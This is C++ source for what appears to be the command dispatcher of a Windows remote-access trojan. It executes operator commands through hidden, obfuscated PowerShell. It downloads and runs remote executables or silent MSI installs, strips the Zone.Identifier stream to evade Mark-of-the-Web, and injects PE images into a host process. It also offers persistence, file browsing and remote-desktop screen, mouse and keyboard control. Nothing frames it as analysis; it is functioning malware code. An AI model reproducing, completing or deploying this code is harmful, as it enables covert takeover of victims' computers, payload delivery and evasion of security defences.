#include "agent.h"

#include <algorithm>
#include <array>
#include <cctype>
#include <cstdint>
#include <cstring>
#include <vector>

static std::string trim_copy(const std::string& s) {
    size_t a = 0;
    size_t b = s.size();
    while (a < b && std::isspace(static_cast<unsigned char>(s[a]))) {
        ++a;
    }
    while (b > a && std::isspace(static_cast<unsigned char>(s[b - 1]))) {
        --b;
    }
    return s.substr(a, b - a);
}

static std::string strip_quotes(std::string s) {
    if (s.size() >= 2) {
        char a = s.front();
        char b = s.back();
        if ((a == '"' && b == '"') || (a == '\'' && b == '\'')) {
            return s.substr(1, s.size() - 2);
        }
    }
    return s;
}

static bool starts_i(const std::string& s, const char* pfx) {
    size_t n = std::strlen(pfx);
    if (s.size() < n) {
        return false;
    }
    for (size_t i = 0; i < n; ++i) {
        if (std::tolower(static_cast<unsigned char>(s[i])) != std::tolower(static_cast<unsigned char>(pfx[i]))) {
            return false;
        }
    }
    return true;
}

static std::string handle_cd(const std::string& rest) {
    std::string arg = trim_copy(rest);
    if (starts_i(arg, "/d")) {
        arg = trim_copy(arg.substr(2));
    }
    arg = strip_quotes(arg);
    if (arg.empty()) {
        return current_directory_utf8() + "\n";
    }
    if (!set_current_directory_utf8(arg)) {
        StrOut oss;
        oss << OBFS("cd: ") << arg << ": " << GetLastError() << "\n";
        return oss.str();
    }
    return current_directory_utf8() + "\n";
}

static std::string list_dir_text(const std::string& path_utf8) {
    std::wstring dir = utf8_to_wide(path_utf8);
    if (dir.empty()) {
        dir = utf8_to_wide(current_directory_utf8());
    }
    if (dir.empty()) {
        return OBFS("ls: no cwd\n");
    }
    if (dir.size() == 2 && dir.back() == L':') {
        dir.push_back(L'\\');
    }
    std::wstring pattern = dir;
    if (pattern.back() != L'\\' && pattern.back() != L'/') {
        pattern.push_back(L'\\');
    }
    pattern += L'*';
    WIN32_FIND_DATAW fd = {};
    HANDLE h = FindFirstFileW(pattern.c_str(), &fd);
    if (h == INVALID_HANDLE_VALUE) {
        return OBFS("ls: not found\n");
    }
    StrOut oss;
    oss << wide_to_utf8(dir) << "\n";
    int n = 0;
    do {
        if (wcscmp(fd.cFileName, L".") == 0 || wcscmp(fd.cFileName, L"..") == 0) {
            continue;
        }
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            oss << wide_to_utf8(fd.cFileName) << "\\\n";
        } else {
            oss << wide_to_utf8(fd.cFileName) << "\n";
        }
        if (++n >= 400) {
            oss << "[truncated]\n";
            break;
        }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
    return oss.str();
}

static std::string oem_to_utf8(const std::string& raw) {
    if (raw.empty()) {
        return raw;
    }
    int wlen = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, raw.data(), static_cast<int>(raw.size()), nullptr, 0);
    if (wlen > 0) {
        return raw;
    }
    UINT cp = CP_OEMCP;
    wlen = MultiByteToWideChar(cp, 0, raw.data(), static_cast<int>(raw.size()), nullptr, 0);
    if (wlen <= 0) {
        cp = CP_ACP;
        wlen = MultiByteToWideChar(cp, 0, raw.data(), static_cast<int>(raw.size()), nullptr, 0);
        if (wlen <= 0) {
            return raw;
        }
    }
    std::wstring w(static_cast<size_t>(wlen), L'\0');
    MultiByteToWideChar(cp, 0, raw.data(), static_cast<int>(raw.size()), w.data(), wlen);
    int u8 = WideCharToMultiByte(CP_UTF8, 0, w.data(), wlen, nullptr, 0, nullptr, nullptr);
    if (u8 <= 0) {
        return raw;
    }
    std::string out(static_cast<size_t>(u8), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), wlen, out.data(), u8, nullptr, nullptr);
    return out;
}

static std::wstring base64_encode_bytes(const void* data, size_t len) {
    static const wchar_t tbl[] = L"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    const auto* p = static_cast<const unsigned char*>(data);
    std::wstring out;
    out.reserve(((len + 2) / 3) * 4);
    for (size_t i = 0; i < len; i += 3) {
        unsigned n = static_cast<unsigned>(p[i]) << 16;
        if (i + 1 < len) { n |= static_cast<unsigned>(p[i + 1]) << 8; }
        if (i + 2 < len) { n |= static_cast<unsigned>(p[i + 2]); }
        out.push_back(tbl[(n >> 18) & 63]);
        out.push_back(tbl[(n >> 12) & 63]);
        out.push_back(i + 1 < len ? tbl[(n >> 6) & 63] : L'=');
        out.push_back(i + 2 < len ? tbl[n & 63] : L'=');
    }
    return out;
}

static bool try_builtin(const std::string& command, std::string& out) {
    std::string s = trim_copy(command);
    if (s.empty()) {
        return false;
    }
    if (s.find('&') != std::string::npos || s.find('|') != std::string::npos) {
        return false;
    }
    if (starts_i(s, "pwd") && (s.size() == 3 || std::isspace(static_cast<unsigned char>(s[3])))) {
        out = current_directory_utf8() + "\n";
        return true;
    }
    auto is_ls = [&](const char* name) {
        size_t n = std::strlen(name);
        return starts_i(s, name) && (s.size() == n || std::isspace(static_cast<unsigned char>(s[n])));
    };
    if (is_ls("ls") || is_ls("dir") || is_ls("ll")) {
        std::string arg;
        size_t sp = s.find(' ');
        if (sp != std::string::npos) {
            arg = strip_quotes(trim_copy(s.substr(sp + 1)));
        }
        out = list_dir_text(arg);
        return true;
    }
    if (starts_i(s, "cd..") && (s.size() == 4 || std::isspace(static_cast<unsigned char>(s[4])))) {
        out = handle_cd("..");
        return true;
    }
    if (starts_i(s, "chdir")) {
        if (s.size() == 5 || std::isspace(static_cast<unsigned char>(s[5]))) {
            out = handle_cd(s.size() > 5 ? s.substr(5) : "");
            return true;
        }
    }
    if (starts_i(s, "cd") && (s.size() == 2 || std::isspace(static_cast<unsigned char>(s[2])) || s[2] == '.')) {
        if (s.size() == 2) {
            out = handle_cd("");
            return true;
        }
        if (std::isspace(static_cast<unsigned char>(s[2])) || s[2] == '.') {
            out = handle_cd(s.substr(2));
            return true;
        }
    }
    return false;
}

std::string exec_shell_command(const std::string& command, size_t max_output) {
    if (command.empty()) {
        return {};
    }

    std::string builtin;
    if (try_builtin(command, builtin)) {
        return builtin;
    }

    SECURITY_ATTRIBUTES sa = {};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;

    HANDLE rd_out = nullptr;
    HANDLE wr_out = nullptr;
    if (!CreatePipe(&rd_out, &wr_out, &sa, 0)) {
        return OBFS("pipe failed\n");
    }
    SetHandleInformation(rd_out, HANDLE_FLAG_INHERIT, 0);

    // Stdin pipe — feed command via stdin instead of -EncodedCommand
    HANDLE rd_in = nullptr;
    HANDLE wr_in = nullptr;
    if (!CreatePipe(&rd_in, &wr_in, &sa, 0)) {
        CloseHandle(rd_out);
        CloseHandle(wr_out);
        return OBFS("pipe failed\n");
    }
    SetHandleInformation(wr_in, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = wr_out;
    si.hStdError = wr_out;
    si.hStdInput = rd_in;

    PROCESS_INFORMATION pi = {};
    // Use -Command - to read from stdin; no -EncodedCommand, no -ep bypass
    std::wstring cmdline = OBFSW(L"powershell.exe") + OBFSW(L" -nop -w hidden -Command -");
    std::vector<wchar_t> mutable_cmd(cmdline.begin(), cmdline.end());
    mutable_cmd.push_back(L'\0');

    BOOL created = CreateProcessW(
        nullptr,
        mutable_cmd.data(),
        nullptr,
        nullptr,
        TRUE,
        CREATE_NO_WINDOW,
        nullptr,
        nullptr,
        &si,
        &pi);

    CloseHandle(wr_out);
    CloseHandle(rd_in);

    if (!created) {
        CloseHandle(rd_out);
        CloseHandle(wr_in);
        StrOut oss;
        oss << OBFS("exec failed: ") << GetLastError() << "\n";
        return oss.str();
    }

    // Write command to PowerShell stdin, then close to signal EOF
    {
        std::string utf8cmd = command + "\nexit\n";
        DWORD written = 0;
        WriteFile(wr_in, utf8cmd.data(), static_cast<DWORD>(utf8cmd.size()), &written, nullptr);
    }
    CloseHandle(wr_in);

    std::string output;
    const DWORD timeout_ms = 30000;
    const DWORD start = GetTickCount();
    std::array<char, 4096> buf{};
    for (;;) {
        const bool done = sys_wait(pi.hProcess, 50) == 0;
        DWORD avail = 0;
        if (PeekNamedPipe(rd_out, nullptr, 0, nullptr, &avail, nullptr) && avail > 0) {
            DWORD read = 0;
            DWORD take = avail > buf.size() ? static_cast<DWORD>(buf.size()) : avail;
            if (ReadFile(rd_out, buf.data(), take, &read, nullptr) && read > 0 && output.size() < max_output) {
                size_t room = max_output - output.size();
                output.append(buf.data(), read > room ? room : read);
            }
            continue;
        }
        if (done) {
            DWORD read = 0;
            while (ReadFile(rd_out, buf.data(), static_cast<DWORD>(buf.size()), &read, nullptr) && read > 0) {
                if (output.size() < max_output) {
                    size_t room = max_output - output.size();
                    output.append(buf.data(), read > room ? room : read);
                }
            }
            break;
        }
        if (GetTickCount() - start > timeout_ms) {
            sys_terminate(pi.hProcess, 1);
            output.append("\n[timeout]\n");
            break;
        }
    }

    sys_wait(pi.hProcess, 1000);
    sys_close(pi.hThread);
    sys_close(pi.hProcess);
    sys_close(rd_out);

    output = oem_to_utf8(output);
    if (output.size() >= max_output) {
        output.append("\n[truncated]\n");
    }
    return output;
}

bool native_exec_detach(const std::wstring& exe_path, const std::wstring& args) {
    if (exe_path.empty()) {
        return false;
    }
    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::wstring cmd = L"\"";
    cmd += exe_path;
    cmd += L"\"";
    if (!args.empty()) {
        cmd += L" ";
        cmd += args;
    }
    std::vector<wchar_t> buf(cmd.begin(), cmd.end());
    buf.push_back(L'\0');
    const DWORD flags = CREATE_NO_WINDOW | DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP;
    BOOL ok = CreateProcessW(
        exe_path.c_str(),
        buf.data(),
        nullptr,
        nullptr,
        FALSE,
        flags | CREATE_BREAKAWAY_FROM_JOB,
        nullptr,
        nullptr,
        &si,
        &pi);
    if (!ok) {
        ok = CreateProcessW(
            exe_path.c_str(),
            buf.data(),
            nullptr,
            nullptr,
            FALSE,
            flags,
            nullptr,
            nullptr,
            &si,
            &pi);
    }
    if (!ok) {
        return false;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return true;
}

static bool read_file_prefix(const std::wstring& path, std::string& out, size_t maxn) {
    out.clear();
    HANDLE hf = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hf == INVALID_HANDLE_VALUE) {
        return false;
    }
    LARGE_INTEGER sz = {};
    if (!GetFileSizeEx(hf, &sz) || sz.QuadPart <= 0) {
        CloseHandle(hf);
        return false;
    }
    size_t n = static_cast<size_t>(sz.QuadPart);
    if (n > maxn) {
        n = maxn;
    }
    out.resize(n);
    DWORD got = 0;
    BOOL ok = ReadFile(hf, out.data(), static_cast<DWORD>(n), &got, nullptr);
    CloseHandle(hf);
    if (!ok || got == 0) {
        out.clear();
        return false;
    }
    out.resize(got);
    return true;
}

static bool bytes_are_pe(const std::string& b) {
    if (b.size() < 0x40 || b[0] != 'M' || b[1] != 'Z') {
        return false;
    }
    const auto* p = reinterpret_cast<const unsigned char*>(b.data());
    uint32_t off = (uint32_t)p[0x3C] | ((uint32_t)p[0x3D] << 8) | ((uint32_t)p[0x3E] << 16) | ((uint32_t)p[0x3F] << 24);
    return off >= 0x40 && off + 4 <= b.size() && p[off] == 'P' && p[off + 1] == 'E';
}

static bool bytes_are_ole(const std::string& b) {
    if (b.size() < 8) {
        return false;
    }
    const auto* p = reinterpret_cast<const unsigned char*>(b.data());
    return p[0] == 0xD0 && p[1] == 0xCF && p[2] == 0x11 && p[3] == 0xE0;
}

static bool bytes_are_html(const std::string& b) {
    size_t i = 0;
    while (i < b.size() && (b[i] == ' ' || b[i] == '\t' || b[i] == '\r' || b[i] == '\n')) {
        ++i;
    }
    if (i >= b.size() || b[i] != '<') {
        return false;
    }
    std::string s = b.substr(i, 16);
    for (char& c : s) {
        if (c >= 'A' && c <= 'Z') {
            c = static_cast<char>(c - 'A' + 'a');
        }
    }
    return s.rfind("<!doctype", 0) == 0 || s.rfind("<html", 0) == 0 || s.rfind("<head", 0) == 0;
}

static std::string html_unescape_url(std::string u) {
    auto repl = [&](const char* a, const char* b) {
        for (;;) {
            size_t p = u.find(a);
            if (p == std::string::npos) {
                break;
            }
            u.replace(p, std::strlen(a), b);
        }
    };
    repl("&amp;", "&");
    repl("&quot;", "");
    repl("&#x2F;", "/");
    repl("&apos;", "");
    return u;
}

static std::string html_pick_direct_url(const std::string& html, const std::string& page) {
    auto take = [](const std::string& s, size_t p) {
        size_t e = p;
        while (e < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[e]);
            if (c <= 32 || c == '"' || c == '\'' || c == '<' || c == '>' || c == ')' || c == '(') {
                break;
            }
            ++e;
        }
        return s.substr(p, e - p);
    };
    size_t p = 0;
    while ((p = html.find("https://download", p)) != std::string::npos) {
        std::string u = html_unescape_url(take(html, p));
        if (u.find("mediafire.com") != std::string::npos) {
            return u;
        }
        p += 8;
    }
    p = 0;
    while ((p = html.find("/file/", p)) != std::string::npos) {
        if (p > 0 && (html[p - 1] == '\'' || html[p - 1] == '"' || html[p - 1] == '=' || html[p - 1] == '(')) {
            std::string rel = take(html, p);
            if (rel.size() > 8 && rel.find("..") == std::string::npos) {
                return OBFS("https://www.mediafire.com") + rel;
            }
        }
        p += 6;
    }
    if (page.find("dropbox.com") != std::string::npos) {
        std::string u = page;
        size_t d = u.find("dl=0");
        if (d != std::string::npos) {
            u.replace(d, 4, "dl=1");
            return u;
        }
        if (u.find("dl=") == std::string::npos) {
            u += (u.find('?') == std::string::npos) ? "?dl=1" : "&dl=1";
            return u;
        }
    }
    return {};
}

static bool download_payload_mem(const std::string& url, std::string& bin, std::string& err) {
    std::string cur = url;
    for (int hop = 0; hop < 4; ++hop) {
        agent_heartbeat_tick();
        if (!http_get_bin_max(utf8_to_wide(cur), bin, 80ull * 1024ull * 1024ull)) {
            err = OBFS("dl");
            return false;
        }
        if (bytes_are_pe(bin)) {
            return true;
        }
        if (!bytes_are_html(bin)) {
            err = OBFS("not_pe");
            return false;
        }
        std::string next = html_pick_direct_url(bin, cur);
        if (next.empty() || next == cur) {
            err = OBFS("html");
            return false;
        }
        cur = next;
    }
    err = OBFS("html");
    return false;
}

bool agent_fetch_pe(const std::string& url, std::string& bin, std::string& err) {
    return download_payload_mem(url, bin, err);
}

static bool download_payload_file(const std::string& url, const std::wstring& dest, bool msi, std::string& err) {
    std::string cur = url;
    for (int hop = 0; hop < 4; ++hop) {
        agent_heartbeat_tick();
        if (!http_download_file(utf8_to_wide(cur), dest)) {
            err = OBFS("dl");
            return false;
        }
        std::string head;
        if (!read_file_prefix(dest, head, 393216)) {
            DeleteFileW(dest.c_str());
            err = OBFS("dl");
            return false;
        }
        if (msi && bytes_are_ole(head)) {
            return true;
        }
        if (!msi && bytes_are_pe(head)) {
            return true;
        }
        if (!bytes_are_html(head)) {
            DeleteFileW(dest.c_str());
            err = OBFS("not_pe");
            return false;
        }
        std::string next = html_pick_direct_url(head, cur);
        DeleteFileW(dest.c_str());
        if (next.empty() || next == cur) {
            err = OBFS("html");
            return false;
        }
        cur = next;
    }
    err = OBFS("html");
    return false;
}

static bool read_file_bin(const std::wstring& path, std::string& bin) {
    bin.clear();
    HANDLE hf = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hf == INVALID_HANDLE_VALUE) {
        return false;
    }
    LARGE_INTEGER sz = {};
    if (!GetFileSizeEx(hf, &sz) || sz.QuadPart <= 0 || sz.QuadPart > 80ll * 1024 * 1024) {
        CloseHandle(hf);
        return false;
    }
    bin.resize(static_cast<size_t>(sz.QuadPart));
    DWORD got = 0;
    BOOL ok = ReadFile(hf, bin.data(), static_cast<DWORD>(bin.size()), &got, nullptr);
    CloseHandle(hf);
    return ok && got == bin.size();
}

static std::string exec_dex(const std::string& url, const std::string& ext_in, const std::string& mode) {
    if (url.empty() || url.find("http") != 0) {
        return OBFS("{\"ok\":0,\"error\":\"url\"}");
    }
    const bool msi = ext_in == OBFS("msi");
    const bool want_map = !msi && mode != OBFS("run");
    if (want_map) {
        std::string pe;
        std::string derr;
        if (!download_payload_mem(url, pe, derr)) {
            StrOut o;
            o << OBFS("{\"ok\":0,\"error\":\"") << (derr.empty() ? OBFS("dl") : derr) << "\"}";
            return o.str();
        }
        const DWORD pid = agent_host_pid();
        if (!pid || pid == GetCurrentProcessId()) {
            return OBFS("{\"ok\":0,\"error\":\"host\"}");
        }
        agent_heartbeat_tick();
        return map_pe_image(pid, reinterpret_cast<const uint8_t*>(pe.data()), pe.size());
    }
    char tmp[MAX_PATH] = {};
    DWORD n = GetTempPathA(MAX_PATH, tmp);
    if (n == 0 || n >= MAX_PATH) {
        return OBFS("{\"ok\":0,\"error\":\"tmp\"}");
    }
    std::string dest(tmp, n);
    if (!dest.empty() && dest.back() != '\\' && dest.back() != '/') {
        dest += '\\';
    }
    dest += std::to_string(GetTickCount64());
    dest += msi ? OBFS(".msi") : OBFS(".exe");
    const std::wstring wdest = utf8_to_wide(dest);
    std::string derr;
    if (!download_payload_file(url, wdest, msi, derr)) {
        DeleteFileW(wdest.c_str());
        StrOut o;
        o << OBFS("{\"ok\":0,\"error\":\"") << (derr.empty() ? OBFS("dl") : derr) << "\"}";
        return o.str();
    }
    const std::string ads = dest + OBFS(":Zone.Identifier");
    sys_delete_file(ads.c_str());
    bool started = false;
    if (msi) {
        started = native_exec_detach(
            OBFSW(L"C:\\Windows\\System32\\msiexec.exe"),
            OBFSW(L"/i \"") + wdest + OBFSW(L"\" /qn /norestart"));
    } else {
        started = native_exec_detach(wdest);
    }
    if (!started) {
        return OBFS("{\"ok\":0,\"error\":\"exec\"}");
    }
    agent_heartbeat_tick();
    return OBFS("{\"ok\":1,\"op\":\"dex\"}");
}

std::string dispatch_command(const std::string& command, size_t max_output) {
    std::string s = trim_copy(command);
    if (s.size() >= 2 && s.front() == '{' && s.back() == '}') {
        std::string op = json_get_string(s, "op");
        if (op == OBFS("dex")) {
            return exec_dex(json_get_string(s, "url"), json_get_string(s, "ext"), json_get_string(s, "mode"));
        }
        if (op == OBFS("map.pe")) {
            unsigned pid = static_cast<unsigned>(json_get_int(s, "pid", 0));
            if (pid == 0) {
                pid = static_cast<unsigned>(agent_host_pid());
            }
            return inject_from_url(OBFS("map.pe"), pid, json_get_string(s, "url"));
        }
        if (op == OBFS("persist")) {
            const bool on = json_get_int(s, "on", 1) != 0;
            const std::string task = json_get_string(s, "at");
            const std::string file = json_get_string(s, "af");
            if (on) {
                return agent_persist_try(task, file, 1)
                    ? OBFS("{\"ok\":1,\"op\":\"persist\"}")
                    : OBFS("{\"ok\":0,\"error\":\"persist\"}");
            }
            agent_persist_remove(task, file);
            return OBFS("{\"ok\":1,\"op\":\"persist\",\"on\":0}");
        }
        if (op == OBFS("fs.list")) {
            return fs_list_json(json_get_string(s, "path"), max_output);
        }
        if (op == OBFS("fs.pwd")) {
            StrOut oss;
            oss << OBFS("{\"ok\":1,\"op\":\"fs.pwd\",\"path\":\"") << json_escape(current_directory_utf8()) << "\"}";
            return oss.str();
        }
        if (op == OBFS("rd.frame")) {
            return rd_frame_json(max_output);
        }
        if (op == OBFS("rd.click")) {
            return rd_click(json_get_int(s, "x"), json_get_int(s, "y"), json_get_int(s, "b", 1));
        }
        if (op == OBFS("rd.key")) {
            return rd_key(json_get_int(s, "k"), json_get_int(s, "down", 1) != 0);
        }
        return OBFS("{\"ok\":0,\"error\":\"unknown_op\"}");
    }
    return exec_shell_command(command, max_output);
}
